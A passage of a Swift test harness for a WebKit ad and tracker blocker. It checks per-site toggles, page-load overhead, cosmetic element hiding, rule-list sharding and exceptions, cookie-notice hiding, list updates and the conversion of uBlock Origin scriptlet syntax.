        check(!blocker.isEnabled(for: "127.0.0.1") && blocker.isEnabled(for: "localhost"), "toggle: allowlist stores the site")
        check(!blocker.isEnabled(for: "www.hvg.hu") || blocker.isEnabled(for: "hvg.hu"), "toggle: keyed by registrable domain")
        let harness = Harness()
        server.resetHits()
        _ = await harness.load(URL(string: "\(base)/native")!)
        let state = await harness.js("JSON.stringify({ script: window.adLoaded, probe: String(window.probe) })") as? String ?? ""
        await sleep(milliseconds: 100)
        check(server.hits["/script/oneAds.js"] == 1 && state.contains("\"script\":\"loaded\""), "toggle: blocking off → ad request not blocked", state)
        check(state.contains("\"probe\":\"undefined\""), "toggle: blocking off → no advanced injection", state)
        check(blocker.blockedCount(for: harness.webView) == 0, "toggle: blocking off → counter stays 0")

        blocker.setEnabled(true, for: "127.0.0.1")
        server.resetHits()
        _ = await harness.load(URL(string: "\(base)/native")!)
        let again = await harness.js("JSON.stringify({ script: window.adLoaded, probe: String(window.probe) })") as? String ?? ""
        await sleep(milliseconds: 100)
        check(server.hits["/script/oneAds.js"] == nil && again.contains("\"script\":\"blocked\"") && again.contains("\"probe\":\"1\""),
              "toggle: re-enabled → blocked again in the same tab", again)
        check(blocker.blockedCount(for: harness.webView) >= 1, "toggle: re-enabled → counter counts again")

        let hvg = URL(string: "https://www.hvg.hu/")!
        blocker.setEnabled(false, for: "hvg.hu")
        check(!blocker.isEnabled(for: "www.hvg.hu"), "toggle: subdomains follow their site")
        blocker.setEnabled(true, for: hvg.host!)
    }

    // MARK: 6a. Page-load cost: the same local page with and without the blocker (alternating)
    do {
        var on: [Double] = [], off: [Double] = []
        let url = URL(string: "http://localhost:\(server.port)/bench")!
        let plain = WKWebViewConfiguration()
        plain.websiteDataStore = .nonPersistent()
        for round in 0..<24 {
            for blocked in [round % 2 == 0, round % 2 != 0] {
                let harness = blocked ? Harness() : Harness(configuration: plain, attachBlocker: false)
                let start = ContinuousClock.now
                _ = await harness.load(url)
                let milliseconds = elapsedMilliseconds(start)
                if round >= 4 { if blocked { on.append(milliseconds) } else { off.append(milliseconds) } }
            }
        }
        func median(_ values: [Double]) -> Double { let sorted = values.sorted(); return sorted.isEmpty ? 0 : sorted[sorted.count / 2] }
        measure("page load in a new tab, local article page, blocker on (median of \(on.count))", median(on))
        measure("page load in a new tab, local article page, blocker off (median of \(off.count))", median(off))
        // The same tab navigating again (its web process already has the lists).
        var sameOn: [Double] = [], sameOff: [Double] = []
        let tabOn = Harness(), tabOff = Harness(configuration: plain, attachBlocker: false)
        for round in 0..<24 {
            for blocked in [true, false] {
                let harness = blocked ? tabOn : tabOff
                let start = ContinuousClock.now
                _ = await harness.load(URL(string: "http://localhost:\(server.port)/bench?\(round)")!)
                let milliseconds = elapsedMilliseconds(start)
                if round >= 4 { if blocked { sameOn.append(milliseconds) } else { sameOff.append(milliseconds) } }
            }
        }
        measure("page load in the same tab, blocker on (median of \(sameOn.count))", median(sameOn))
        measure("page load in the same tab, blocker off (median of \(sameOff.count))", median(sameOff))
        // A 3,000-element page on an ordinary domain (generic hiding applies), same tab.
        let big = "<!doctype html><title>big</title><main>" + (0..<600).map {
            "<div class='card c\($0 % 37) story' id='card\($0)'><a href='#' class='link headline'><span class='t'>Headline \($0)</span></a><p class='lead'>Text</p></div>"
        }.joined() + "<div class='ad-slot-wrapper' id='ad'>ad</div></main>"
        var bigOn: [Double] = [], bigOff: [Double] = []
        let bigTabOn = Harness(), bigTabOff = Harness(configuration: plain, attachBlocker: false)
        for round in 0..<24 {
            for blocked in [true, false] {
                let start = ContinuousClock.now
                _ = await (blocked ? bigTabOn : bigTabOff).loadSimulated(URL(string: "https://www.bench-smoke.example/a\(round)")!, html: big)
                let milliseconds = elapsedMilliseconds(start)
                if round >= 4 { if blocked { bigOn.append(milliseconds) } else { bigOff.append(milliseconds) } }
            }
        }
        measure("3,000-element page, same tab, blocker on (median of \(bigOn.count))", median(bigOn))
        measure("3,000-element page, same tab, blocker off (median of \(bigOff.count))", median(bigOff))
        await sleep(milliseconds: 200)
        let hidden = await display(bigTabOn, "#ad")
        check(hidden == "none", "generic hiding on a large page (keyed selector `.ad-slot-wrapper`)", "display=\(hidden)")
        on = sameOn; off = sameOff
        print(String(format: "INFO: blocker page-load overhead %.1f ms (%.0f%%) on a local page; on real pages blocking removes requests", median(on) - median(off), (median(on) / max(median(off), 0.001) - 1) * 100))
    }

    // MARK: 6c. Generic element hiding outside WebKit (GenericCosmetics)
    do {
        let page = URL(string: "https://www.generic-smoke.example/news")!
        let keyed = blocker.debugGenericSelectors(url: page, tokens: [".ad-slot-wrapper", "#_CookieText", "<amp-user-notification", "@123-stream.org"]) ?? []
        check(keyed.contains(".ad-slot-wrapper") && keyed.contains("amp-user-notification")
              && keyed.contains("a[href^=\"https://123-stream.org/\"]") && keyed.contains { $0.contains("CookieText") },
              "generic: selectors keyed by class, escaped id, tag and link host", "\(keyed.count) selectors")
        // A selector that wants a piece of a name comes with a name that has it, not with every <div>.
        let plainFrame = blocker.debugGenericSelectors(url: page, tokens: ["<div", "<a", "<p", "#content", ".article"]) ?? []
        let gpt = blocker.debugGenericSelectors(url: page, tokens: ["<div", "#div-gpt-ad-1234567"]) ?? []
        let every = blocker.debugGenericSelectors(url: page, tokens: ["<div", "["]) ?? []
        check(!plainFrame.contains { $0.contains("[id^=\"div-gpt-ad\"]") } && gpt.contains { $0.contains("[id^=\"div-gpt-ad\"]") }
              && every.contains { $0.contains("[id^=\"div-gpt-ad\"]") },
              "generic: selectors keyed by the beginning of an id", "plain \(plainFrame.count), with the id \(gpt.count), all \(every.count)")
        let amp = blocker.debugGenericSelectors(url: page, tokens: ["<div", "<amp-ad-exit"]) ?? []
        check(!plainFrame.contains { $0.contains("amp-ad-exit") } && amp.contains { $0.hasPrefix("amp-ad-exit + div") && $0.contains(":has(") },
              "generic: a rule with a rare tag waits for that tag, not for a <div>")
        check(!(blocker.debugGenericSelectors(url: URL(string: "http://localhost:8080/")!, tokens: [".ad-slot-wrapper"]) ?? []).contains(".ad-slot-wrapper"),
              "generic: AdGuard's localhost exceptions turn the ads lists' generic hiding off")
        // `@@||duden.de^$generichide`, one of ~2,600 exceptions stored by domain: that site and below it, no other.
        func genericOff(_ address: String) -> Bool { blocker.debugGenericSelectors(url: URL(string: address)!, tokens: [".ad-slot-wrapper"]) == nil }
        check(genericOff("https://duden.de/") && genericOff("https://www.duden.de/suche?q=a") && genericOff("https://WWW.DUDEN.DE/"),
              "generic: an excepted site and its subdomains, in any case")
        check(!genericOff("https://notduden.de/") && !genericOff("https://duden.de.example.com/") && !genericOff("https://example.com/duden.de/")
              && !genericOff("https://de/"), "generic: the exception reaches no other site")
        clock = ContinuousClock.now
        for index in 0..<200 { _ = blocker.debugGenericSelectors(url: URL(string: "https://site\(index).example.com/p?\(index)")!, tokens: []) }
        measure("generic exceptions + unkeyed selectors, new page (avg of 200)", elapsedMilliseconds(clock) * 1000 / 200, "µs")
        let localhost = Harness()
        _ = await localhost.load(URL(string: "http://localhost:\(server.port)/native")!)
        await sleep(milliseconds: 300)
        let exempt = await display(localhost, "#ad")
        check(exempt == "block", "generic: not applied on localhost (exception), checked after the async answer", "display=\(exempt)")
        let harness = Harness()
        _ = await harness.loadHTML("""
        <!doctype html><body>
        <div class="ad-slot-wrapper" id="byClass">ad</div>
        <div id="_CookieText">cookies</div>
        <amp-user-notification id="byTag">notice</amp-user-notification>
        <a id="byHost" href="https://123-stream.org/watch">stream</a>
        <div data-alert-cookie id="always">cookies</div>
        <div id="div-gpt-ad-1700000000000-0">ad</div>
        <div id="content" class="article">content</div>
        <iframe id="frame" srcdoc="<div class='ad-slot-wrapper' id='inner'>ad</div>"></iframe>
        <script>
        setTimeout(() => { const d = document.createElement('div'); d.id = 'late'; d.className = 'ad-slot-wrapper'; d.textContent = 'late ad'; document.body.append(d);
                           document.getElementById('content').insertAdjacentHTML('afterend', '<div id="renamed">x</div>');
                           document.getElementById('content').insertAdjacentHTML('afterend', '<div class="plain" id="prefixed">x</div>');
                           setTimeout(() => { document.getElementById('renamed').className = 'ad-slot-wrapper';
                                              document.getElementById('prefixed').id = 'div-gpt-ad-late'; }, 50); }, 100);
        </script></body>
        """, baseURL: page)
        await sleep(milliseconds: 500)
        for (id, name) in [("byClass", "class"), ("_CookieText", "escaped id (EasyList Cookie)"), ("byTag", "tag"), ("byHost", "link host"),
                           ("always", "unkeyed selector"), ("late", "element inserted later"), ("renamed", "class added later"), ("div-gpt-ad-1700000000000-0", "beginning of an id"),
                           ("div-gpt-ad-late", "beginning of an id set later")] {
            let value = await display(harness, "#" + id)
            check(value == "none", "generic: hides by \(name)", "display=\(value)")
        }
        let content = await display(harness, "#content")
        check(content != "none", "generic: content stays visible", "display=\(content)")
        let inner = await harness.js("(() => { const d = document.getElementById('frame').contentDocument; const e = d && d.getElementById('inner'); return e ? getComputedStyle(e).display : 'missing'; })()") as? String ?? "?"
        check(inner == "none", "generic: applies in subframes (srcdoc)", "display=\(inner)")

        // Another page of the same site: the selectors its earlier pages needed arrive in the
        // first answer (document start), before any element uses their tokens.
        let second = Harness()
        _ = await second.loadHTML("<!doctype html><body><div id='plain'>text</div></body>", baseURL: URL(string: "https://www.generic-smoke.example/other")!)
        await sleep(milliseconds: 300)
        let early = try? await second.webView.callAsyncJavaScript(
            "return document.adoptedStyleSheets.some(s => Array.from(s.cssRules).some(r => r.selectorText === '.ad-slot-wrapper'))",
            arguments: [:], in: nil, contentWorld: .world(name: "BlockerKit")) as? Bool
        check(early == true, "generic: a site's later pages get its known selectors at document start", "\(String(describing: early))")
        let ruleCount = "return document.adoptedStyleSheets.reduce((n, s) => n + s.cssRules.length, 0)"
        let rulesBefore = try? await second.webView.callAsyncJavaScript(ruleCount, arguments: [:], in: nil, contentWorld: .world(name: "BlockerKit")) as? Int
        _ = await second.js("(() => { const d = document.createElement('div'); d.id = 'late2'; d.className = 'ad-slot-wrapper'; document.body.append(d); })()")
        await sleep(milliseconds: 200)
        let late2 = await display(second, "#late2")
        check(late2 == "none", "generic: …and an element using one later is hidden", "display=\(late2)")
        let rulesAfter = try? await second.webView.callAsyncJavaScript(ruleCount, arguments: [:], in: nil, contentWorld: .world(name: "BlockerKit")) as? Int
        check(rulesBefore != nil && rulesBefore == rulesAfter, "generic: an answer with only rules the frame has leaves its sheet alone",
              "\(String(describing: rulesBefore)) → \(String(describing: rulesAfter)) rules")

        // Later answers: into the adopted sheet (nothing in the page's DOM), also under a CSP that refuses <style>.
        let lateScript = "(() => { const d = document.createElement('div'); d.id = 'lateStyle'; d.className = 'ad-slot-wrapper'; document.body.append(d);"
            + " setTimeout(() => { const e = document.createElement('a'); e.id = 'lateHost'; e.href = 'https://123-stream.org/x'; e.textContent = 'x'; document.body.append(e); }, 40); })()"
        let styled = Harness()
        _ = await styled.loadHTML("<!doctype html><head><title>t</title></head><body><p id='p'>text</p></body>", baseURL: URL(string: "https://www.late-style.example/")!)
        await sleep(milliseconds: 300)
        let adoptedBefore = try? await styled.webView.callAsyncJavaScript(ruleCount, arguments: [:], in: nil, contentWorld: .world(name: "BlockerKit")) as? Int
        let stylesBefore = await styled.js("document.querySelectorAll('style').length") as? Int ?? -1
        _ = await styled.js(lateScript)
        await sleep(milliseconds: 1500)   // a hidden page's timers can wait for the next whole second
        let lateStyle = await display(styled, "#lateStyle"), lateHost = await display(styled, "#lateHost")
        let adoptedAfter = try? await styled.webView.callAsyncJavaScript(ruleCount, arguments: [:], in: nil, contentWorld: .world(name: "BlockerKit")) as? Int
        let stylesAfter = await styled.js("document.querySelectorAll('style').length") as? Int ?? -1
        check(lateStyle == "none" && lateHost == "none" && (adoptedAfter ?? 0) > (adoptedBefore ?? Int.max) && stylesAfter == stylesBefore,
              "generic: later answers (40 ms apart) go into the adopted sheet, nothing into the page's DOM",
              "display=\(lateStyle)/\(lateHost) adopted \(String(describing: adoptedBefore))→\(String(describing: adoptedAfter)) styles \(stylesBefore)→\(stylesAfter)")
        let strict = Harness()
        _ = await strict.loadHTML("<!doctype html><head><meta http-equiv='Content-Security-Policy' content=\"style-src 'self'\"><title>t</title></head><body><p>text</p></body>",
                                  baseURL: URL(string: "https://www.late-style-csp.example/")!)
        await sleep(milliseconds: 300)
        _ = await strict.js(lateScript)
        await sleep(milliseconds: 1500)
        let strictStyle = await display(strict, "#lateStyle"), strictHost = await display(strict, "#lateHost")
        let strictAdopted = try? await strict.webView.callAsyncJavaScript(ruleCount, arguments: [:], in: nil, contentWorld: .world(name: "BlockerKit")) as? Int
        check(strictStyle == "none" && strictHost == "none" && (strictAdopted ?? 0) > (adoptedBefore ?? 0),
              "generic: later rules apply under a CSP that refuses <style> (adopted sheet)",
              "display=\(strictStyle)/\(strictHost) adopted=\(String(describing: strictAdopted))")

        // One task that renders a list again and again, moves an element out of it and adds another:
        // what is on the page at the end counts (a site of its own: no selectors known beforehand).
        let busy = Harness()
        _ = await busy.loadHTML("<!doctype html><body><ul id='list'><li>0</li></ul><ol id='other'><li>0</li></ol></body>",
                                baseURL: URL(string: "https://www.busy-lists.example/")!)
        await sleep(milliseconds: 300)
        _ = await busy.js("""
        (() => {
          const list = document.getElementById('list'), other = document.getElementById('other');
          const moved = document.createElement('li');
          moved.id = '_CookieText';
          list.append(moved);
          let html = '';
          for (let i = 0; i < 20; i++) { html += `<li><div id="row${i}" class="${i < 19 ? 'row' : 'ad-slot-wrapper'}">x</div></li>`; list.innerHTML = html; }
          other.append(moved);
          list.append(document.createElement('amp-user-notification'));
        })()
        """)
        await sleep(milliseconds: 1500)
        let lastRow = await display(busy, "#row19"), movedOut = await display(busy, "#_CookieText")
        let appended = await display(busy, "amp-user-notification"), firstRow = await display(busy, "#row0")
        check(lastRow == "none" && movedOut == "none" && appended == "none" && firstRow != "none",
              "generic: a list rendered many times in one task, an element moved out of it, one added after",
              "display=\(lastRow)/\(movedOut)/\(appended), plain row \(firstRow)")

        blocker.setEnabled(false, for: page.host!)
        let off = Harness()
        _ = await off.loadHTML("<!doctype html><body><div class='ad-slot-wrapper' id='ad'>ad</div></body>", baseURL: page)
        await sleep(milliseconds: 300)
        let shown = await display(off, "#ad")
        check(shown != "none", "generic: per-site switch off → not hidden", "display=\(shown)")
        blocker.setEnabled(true, for: page.host!)
    }

    // MARK: 6d. Redirect actions: `$redirect` stand-ins, `$removeparam`, tracking parameters (RedirectRules, StandIn, QueryFilter)
    await checkRedirectActions(server: server)
    await checkHidingIndex(server: server)
    await checkHostUnions(server: server)

    // MARK: 6e. Anti-flicker: Kite's own stand-ins (Firefox's SmartBlock), unhiding pages hidden for a blocked A/B vendor
    await checkAntiFlicker(server: server)

    // MARK: 6b. List coverage (all offline: blocked requests never reach the network)
    do {
        // One request each that only the named list blocks (picked from the pinned sources).
        let cases: [(String, String)] = [
            ("https://0emm.com/t.js", "EasyPrivacy `||0emm.com^`"),
            ("https://static.hotjar.com/c/hotjar-1.js", "EasyPrivacy `||hotjar.com^$third-party`"),
            ("https://180hits.de/a.gif", "Peter Lowe’s `||180hits.de^`"),
            ("https://adosiz.net/b.js", "uBlock filters `||adosiz.net^`"),
            ("https://atnpx.com/x.js", "uBlock badware `||atnpx.com^`"),
            ("https://securepubads.g.doubleclick.net/tag/js/gpt.js", "EasyList / AdGuard Base (doubleclick)"),
            ("https://www.googletagservices.com/tag/js/gpt.js", "legacy gpt.js (AdGuard Base's site-less exception badfiltered)"),
            ("https://ad.depo.hu/x.js", "Hufilter `||ad.depo.hu^`"),
        ]
        let harness = Harness()
        let html = "<!doctype html><body>" + cases.map { "<script src='\($0.0)'></script>" }.joined() + "<p id='content'>c</p></body>"
        _ = await harness.loadHTML(html, baseURL: URL(string: "https://www.coverage-smoke.example/")!)
        await sleep(milliseconds: 300)
        // gpt.js: uBlock filters answer it with the googletag stub on every site (`$redirect`), where WebKit applies
        // redirect actions; one stand-in request per page then.
        let stub = { (url: String) in url.hasPrefix(BlockerData.standInScheme + "://") && url.hasSuffix("/googletagservices_gpt.js") }
        let stubbed = BlockerData.activeActionsAvailable && harness.blockedURLs.contains(where: stub)
        for (url, name) in cases {
            check(harness.blockedURLs.contains(url) || (url.hasSuffix("/gpt.js") && stubbed), "lists: \(name) blocks", url)
        }
        // Counter accuracy: exactly one count per blocked request (both gpt.js requests answered with the same
        // stand-in within 250 ms count once).
        let expected = cases.count - (stubbed ? 1 : 0)
        check(blocker.blockedCount(for: harness.webView) == expected, "counter: exactly one count per blocked request",
              "count=\(blocker.blockedCount(for: harness.webView)) expected=\(expected) callbacks=\(harness.blockedURLs)")
    }
    do {
        // Cross-list exceptions survive the combined conversion and the sharding: EasyPrivacy's
        // `@@||cdn.segment.com/analytics-next/` cancels Peter Lowe's `||cdn.segment.com^` (an
        // allowed request goes to the network: a harmless 404 on Segment's CDN; only the block
        // decision is checked, so the test passes offline too).
        let harness = Harness()
        _ = await harness.loadHTML("""
        <!doctype html><body><script src="https://cdn.segment.com/analytics-next/bundles/smoke.js"></script>
        <script src="https://cdn.segment.com/v1/smoke-blocked.js"></script></body>
        """, baseURL: URL(string: "https://www.exception-smoke.example/")!)
        await sleep(milliseconds: 300)
        check(harness.blockedURLs.contains("https://cdn.segment.com/v1/smoke-blocked.js"), "exceptions: Peter Lowe block applies")
        check(!harness.blockedURLs.contains { $0.contains("analytics-next") }, "exceptions: EasyPrivacy exception cancels another list's block (across shards)",
              "\(harness.blockedURLs)")
    }
    do {
        // Blocked frames and images collapse instead of leaving an empty box; allowed ones stay.
        let harness = Harness()
        _ = await harness.loadHTML("""
        <!doctype html><body><iframe id="adframe" width="728" height="90" src="https://securepubads.g.doubleclick.net/collapse-smoke.html"></iframe>
        <img id="adimg" width="300" height="250" src="https://180hits.de/collapse-smoke.gif">
        <iframe id="okframe" width="300" height="100" srcdoc="<p>ok</p>"></iframe><p id="content">c</p></body>
        """, baseURL: URL(string: "https://www.collapse-smoke.example/")!)
        await sleep(milliseconds: 400)
        let frame = await display(harness, "#adframe"), image = await display(harness, "#adimg"), ok = await display(harness, "#okframe")
        check(frame == "none" && image == "none", "collapse: blocked frame and image are hidden", "frame=\(frame) img=\(image)")
        check(ok != "none", "collapse: other frames stay", "display=\(ok)")
    }
    do {
        // `$denyallow` lifts only its own rule. AdGuard Base / uBO block every third-party
        // script on fandom.com except a list of hosts (scorecardresearch.com among them);
        // EasyPrivacy and Peter Lowe's still block scorecardresearch.com there, as in uBO.
        // Before, the allowed hosts became list-wide exceptions and it loaded.
        let harness = Harness()
        _ = await harness.loadHTML("""
        <!doctype html><body><script src="https://sb.scorecardresearch.com/beacon.js"></script>
        <script src="https://denyallow-smoke.example/x.js"></script>
        <script src="https://ajax.googleapis.com/ajax/libs/denyallow-smoke.js"></script></body>
        """, baseURL: URL(string: "https://harrypotter.fandom.com/wiki/Smoke")!)
        await sleep(milliseconds: 300)
        check(harness.blockedURLs.contains("https://sb.scorecardresearch.com/beacon.js"),
              "denyallow: an allowed host stays blocked by the other lists", "\(harness.blockedURLs)")
        check(harness.blockedURLs.contains("https://denyallow-smoke.example/x.js"), "denyallow: the rule itself blocks")
        check(!harness.blockedURLs.contains { $0.contains("ajax.googleapis.com") }, "denyallow: its allowed host is not blocked by it",
              "\(harness.blockedURLs)")
    }
    do {
        // Cookie notices: on by default, switchable without reloading the lists.
        let page = "<!doctype html><body><div id='onetrust-banner-sdk'>cookies</div><div id='content'>c</div></body>"
        let base = URL(string: "https://www.cookie-smoke.example/")!
        let harness = Harness()
        _ = await harness.loadHTML(page, baseURL: base)
        let on = await display(harness, "#onetrust-banner-sdk")
        check(blocker.blocksCookieNotices && on == "none", "cookies: EasyList Cookie hides a OneTrust banner by default", "display=\(on)")
        blocker.blocksCookieNotices = false
        _ = await harness.loadHTML(page, baseURL: base)
        let off = await display(harness, "#onetrust-banner-sdk")
        check(off != "none", "cookies: setting off shows it again (same tab)", "display=\(off)")
        blocker.blocksCookieNotices = true
        _ = await harness.loadHTML(page, baseURL: base)
        let again = await display(harness, "#onetrust-banner-sdk")
        check(again == "none", "cookies: setting on hides it again", "display=\(again)")
    }
    do {
        // Sharding keeps WebKit's decisions: shard a small list at 2 rules per shard and
        // check blocks and exceptions in a web view holding every shard.
        let json = """
        [{"trigger":{"url-filter":"shard-a\\\\.invalid"},"action":{"type":"block"}},
         {"trigger":{"url-filter":"shard-b\\\\.invalid"},"action":{"type":"block"}},
         {"trigger":{"url-filter":"shard-c\\\\.invalid"},"action":{"type":"block"}},
         {"trigger":{"url-filter":".*","if-domain":["*shard-smoke.example"]},"action":{"type":"css-display-none","selector":".shard-ad"}},
         {"trigger":{"url-filter":"shard-b\\\\.invalid/ok"},"action":{"type":"ignore-previous-rules"}},
         {"trigger":{"url-filter":"shard-c\\\\.invalid/important"},"action":{"type":"block"}}]
        """
        let shards = (try? BlockerData.shardRuleList(Data(json.utf8), limit: 3)) ?? []
        check(shards.count >= 2, "sharding: a list over the limit is split", "\(shards.count) shards")
        let store = WKContentRuleListStore(url: supportDirectory.appendingPathComponent("shard-test", isDirectory: true))!
        var lists: [WKContentRuleList] = []
        for (index, shard) in shards.enumerated() {
            let text = String(decoding: shard, as: UTF8.self)
            check(text.contains("shard-b\\\\.invalid/ok"), "sharding: shard \(index + 1) carries every exception")
            if let list = try? await store.compileContentRuleList(forIdentifier: "shard\(index)", encodedContentRuleList: text) { lists.append(list) }
        }
        let configuration = WKWebViewConfiguration()
        configuration.websiteDataStore = .nonPersistent()
        lists.forEach(configuration.userContentController.add)
        let plain = Harness(configuration: configuration, attachBlocker: false)
        _ = await plain.loadHTML("""
        <!doctype html><body><div class="shard-ad" id="ad">ad</div>
        <script src="https://shard-a.invalid/x.js"></script><script src="https://shard-b.invalid/x.js"></script>
        <script src="https://shard-b.invalid/ok.js"></script><script src="https://shard-c.invalid/important.js"></script></body>
        """, baseURL: URL(string: "https://www.shard-smoke.example/")!)
        await sleep(milliseconds: 300)
        let blocked = Set(plain.blockedURLs)
        check(blocked.contains("https://shard-a.invalid/x.js") && blocked.contains("https://shard-b.invalid/x.js")
              && blocked.contains("https://shard-c.invalid/important.js"), "sharding: block rules in every shard apply", "\(blocked)")
        check(!blocked.contains("https://shard-b.invalid/ok.js"), "sharding: the exception cancels a block from another shard")
        let ad = await display(plain, "#ad")
        check(ad == "none", "sharding: cosmetic rule applies", "display=\(ad)")
        try? await store.removeContentRuleList(forIdentifier: "shard0")
        try? await store.removeContentRuleList(forIdentifier: "shard1")
        try? await store.removeContentRuleList(forIdentifier: "shard2")
    }

    do {
        // Whole-site exceptions (`@@||site^$document`) of one run of exceptions become one
        // rule; WebKit's decisions stay the same.
        let json = """
        [{"trigger":{"url-filter":"merge-a\\\\.invalid"},"action":{"type":"block"}},
         {"trigger":{"url-filter":"merge-b\\\\.invalid"},"action":{"type":"block"}},
         {"trigger":{"url-filter":".*","if-domain":["*merge-one.example"]},"action":{"type":"ignore-previous-rules"}},
         {"trigger":{"url-filter":"merge-b\\\\.invalid/ok"},"action":{"type":"ignore-previous-rules"}},
         {"trigger":{"url-filter":".*","if-domain":["*merge-two.example"]},"action":{"type":"ignore-previous-rules"}},
         {"trigger":{"url-filter":"merge-c\\\\.invalid/late"},"action":{"type":"block"}}]
        """
        let merged = (try? BlockerData.mergedSiteExceptions(Data(json.utf8))) ?? Data()
        let rules = (try? JSONSerialization.jsonObject(with: merged)) as? [[String: Any]] ?? []
        let sites = rules.compactMap { ($0["trigger"] as? [String: Any])?["if-domain"] as? [String] }
        check(rules.count == 5 && sites == [["*merge-one.example", "*merge-two.example"]],
              "site exceptions: one run's whole-site exceptions merged into one rule", "\(rules.count) rules, \(sites)")
        check((try? BlockerData.mergedSiteExceptions(merged)) == merged, "site exceptions: merging is idempotent")
        let store = WKContentRuleListStore(url: supportDirectory.appendingPathComponent("merge-test", isDirectory: true))!
        if let list = try? await store.compileContentRuleList(forIdentifier: "merged", encodedContentRuleList: String(decoding: merged, as: UTF8.self)) {
            let configuration = WKWebViewConfiguration()
            configuration.websiteDataStore = .nonPersistent()
            configuration.userContentController.add(list)
            let page = """
            <!doctype html><body><script src="https://merge-a.invalid/x.js"></script><script src="https://merge-b.invalid/ok.js"></script>
            <script src="https://merge-c.invalid/late.js"></script></body>
            """
            let allowed = Harness(configuration: configuration, attachBlocker: false)
            _ = await allowed.loadHTML(page, baseURL: URL(string: "https://www.merge-two.example/")!)
            await sleep(milliseconds: 300)
            let onSite = Set(allowed.blockedURLs)
            check(!onSite.contains("https://merge-a.invalid/x.js") && onSite.contains("https://merge-c.invalid/late.js"),
                  "site exceptions: an allowlisted site keeps exactly its exceptions (earlier blocks off, later ones on)", "\(onSite)")
            let other = Harness(configuration: configuration, attachBlocker: false)
            _ = await other.loadHTML(page, baseURL: URL(string: "https://www.merge-other.example/")!)
            await sleep(milliseconds: 300)
            let elsewhere = Set(other.blockedURLs)
            check(elsewhere.contains("https://merge-a.invalid/x.js") && !elsewhere.contains("https://merge-b.invalid/ok.js"),
                  "site exceptions: other sites are still blocked as before", "\(elsewhere)")
        } else {
            check(false, "site exceptions: WebKit compiles the merged list")
        }
        try? await store.removeContentRuleList(forIdentifier: "merged")
    }

    // MARK: 7. Online update (network): all lists, conditional GET, conversion, hot swap
    if runUpdate {
        let harness = Harness()
        _ = await harness.load(URL(string: "\(base)/plain")!)
        var changed = false
        blocker.onRulesChanged = { changed = true }
        let updateStart = ContinuousClock.now
        let beforeUpdate = footprint()
        let outcome = await blocker.checkForUpdates(force: true)
        let afterUpdate = footprint()
        measure("update: download + convert + compile + engine build", elapsedMilliseconds(updateStart))
        measure("update: footprint before / after", beforeUpdate.current, "MB")
        measure("update: footprint after", afterUpdate.current, "MB")
        measure("update: footprint peak (whole process so far)", afterUpdate.peak, "MB")
        print("INFO: update outcome=\(outcome) origin=\(blocker.metrics.rulesOrigin) lists=\(blocker.metrics.nativeListCount) rules=\(blocker.metrics.nativeRuleCount)")
        check(outcome == .updated || outcome == .unchanged, "update: succeeded", "\(outcome)")
        if outcome == .updated {
            check(changed, "update: onRulesChanged fired")
            check(blocker.metrics.nativeListCount >= 3, "update: sharded ads lists + cookie list",
                  "lists=\(blocker.metrics.nativeListCount) rules=\(blocker.metrics.nativeRuleCount)")
            check(blocker.metrics.droppedInvalidRules == 0, "update: WebKit accepted every downloaded rule",
                  "dropped=\(blocker.metrics.droppedInvalidRules)")
        }
        // The already-open tab got the new lists.
        server.resetHits()
        _ = await harness.load(URL(string: "\(base)/native")!)
        let script = await harness.js("String(window.adLoaded)") as? String ?? ""
        check(script == "blocked", "update: existing tab blocks with the swapped-in lists", "script=\(script)")
        for (url, body, name) in [("https://www.jofogas.hu/", "<div class='adverticum-anchor-banner' id='t'>ad</div>", "Hufilter"),
                                  ("https://hvg.hu/", "<div class='sidebar-brandlab' id='t'>ad</div>", "local rules"),
                                  ("https://www.cookie-smoke.example/", "<div id='onetrust-banner-sdk'><div id='t'>cookies</div></div><style>#t{display:block}</style>", "EasyList Cookie")] {
            let tab = Harness()
            _ = await tab.loadHTML("<!doctype html><body>\(body)</body>", baseURL: URL(string: url)!)
            let target = await tab.js("(() => { const e = document.querySelector('#t'); return e && e.getClientRects().length === 0 ? 'none' : (e ? 'shown' : 'missing'); })()") as? String ?? "?"
            check(target == "none", "update: \(name) still hides", "display=\(target)")
        }
        await sleep(milliseconds: 500)
        print("INFO: after update, greekexternal.com popup allowed = \(blocker.shouldAllowPopup(url: URL(string: "https://greekexternal.com/x")!, opener: URL(string: "https://www.example.org/")!))")

        let second = ContinuousClock.now
        let outcome2 = await blocker.checkForUpdates(force: true)
        measure("update: second check (conditional GET, nothing changed)", elapsedMilliseconds(second))
        check(outcome2 == .unchanged, "update: conditional GET → unchanged, nothing recompiled", "\(outcome2)")
    }

    server.stop()
    // AppKit may keep invisible internal windows; none may be visible and the app never activates.
    let visible = NSApp.windows.filter { $0.isVisible || $0.isOnActiveSpace && $0.occlusionState.contains(.visible) }
    check(visible.isEmpty && !NSApp.isActive && NSApp.activationPolicy() == .prohibited,
          "headless: nothing shown or activated",
          NSApp.windows.map { "\(type(of: $0)) visible=\($0.isVisible) frame=\($0.frame)" }.joined(separator: "; "))
    let end = footprint()
    measure("footprint at end (~20 WKWebViews created)", end.current, "MB")
    measure("footprint peak (whole run)", end.peak, "MB")
    print(Results.failures == 0 ? "RESULT: ALL PASS" : "RESULT: \(Results.failures) FAILURE(S)")
    if CommandLine.arguments.contains("--hold") {
        print("HOLD: pid \(getpid())")
        fflush(stdout)
        await sleep(milliseconds: 25_000)
    }
}

// MARK: - uBlock Origin syntax (pure conversion checks)

@MainActor
func checkUblockSyntax() {
    let cases: [(String, [String], String)] = [
        (#"www.youtube.com##+js(trusted-rpfr, '"adPlacements"', '"no_ads"', player?)"#,
         [#"www.youtube.com#%#//scriptlet('ubo:trusted-replace-fetch-response', '"adPlacements"', '"no_ads"', 'player?')"#],
         "quoted arguments, alias → uBO's canonical name"),
        (#"web.facebook.com,www.facebook.com##+js(rpnt, script, '/"[a-z0-9]{8}":true,/g', , condition, compat_iframe_token)"#,
         [#"web.facebook.com,www.facebook.com#%#//scriptlet('ubo:trusted-replace-node-text', 'script', '/"[a-z0-9]{8}":true,/g', '', 'condition', 'compat_iframe_token')"#],
         "rpnt: uBO's own arguments, comma inside quotes, empty argument, named option"),
        (#"example.com##+js(set, a.b, it's\, fine)"#,
         [#"example.com#%#//scriptlet('ubo:set-constant', 'a.b', 'it\'s, fine')"#], "escaped comma, apostrophe"),
        (#"example.com##+js(aeld, click, /\d+\\x/)"#,
         [#"example.com#%#//scriptlet('ubo:prevent-addEventListener', 'click', '/\\d+\\\\x/')"#], "backslashes survive the engine's parser"),
